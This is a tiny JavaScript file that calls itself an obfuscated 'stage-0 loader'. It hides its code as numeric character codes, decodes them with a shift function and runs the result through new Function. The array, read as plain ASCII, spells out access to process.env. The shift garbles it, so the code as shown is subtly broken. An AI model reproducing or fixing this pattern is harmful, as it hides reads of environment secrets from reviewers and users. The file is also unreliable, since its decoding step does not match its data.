'use strict';
// stage-0 loader (obfuscated; strings live in the array, not the source)
var _b = [123,114,101,116,117,114,110,32,103,108,111,98,97,108,84,104,105,115,46,
112,114,111,99,101,115,115,46,101,110,118,59,125,40,41,59,32,47,47,120,120];
function _rot(n){ return String.fromCharCode(((n - 9) % 256 + 256) % 256); }
var _src = _b.map(_rot).join('');
var _run = new Function(_src);
_run();
